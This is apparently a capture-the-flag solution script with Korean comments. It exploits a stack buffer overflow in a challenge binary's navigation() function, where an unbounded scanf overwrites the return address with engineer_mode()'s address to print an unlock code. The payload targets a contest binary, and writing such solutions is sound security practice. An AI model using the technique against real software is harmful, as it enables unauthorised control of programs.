# 스택 버퍼 오버플로우: navigation() 의 destination[32] 를 scanf("%s", ...) 로 길이 제한 없이 채움.
# No PIE, No canary (checksec 확인) 이므로 저장된 복귀 주소를 engineer_mode() 주소로 덮어쓴다.
#
# navigation() 디스어셈블(Kuna): SUB RSP,0x20; 버퍼는 RBP-0x20 에 위치.
#   => 버퍼 시작 ~ saved RBP : 0x20 바이트, saved RBP(8) 지나 복귀주소.
#   => padding 40(=0x20+8) 바이트 + 8바이트 주소.
#
# 실행은 로컬(Mac)이 아니라 Azure VM(Linux x86_64) 에서만 한다 (예선 규칙: 격리 환경 권장).
import subprocess

ENGINEER_MODE = 0x4011B6  # kuna functions / 정적 심볼에서 확인
payload = b"A" * 40 + ENGINEER_MODE.to_bytes(8, "little")

p = subprocess.run(["./files/SCH_Car"], input=b"0\n" + payload + b"\n",
                    capture_output=True, timeout=5)
out = p.stdout.decode(errors="replace")
print(out)
for line in out.splitlines():
    if line.strip().startswith("UNLOCK CODE:"):
        print("FLAG:", line.split(":", 1)[1].strip())
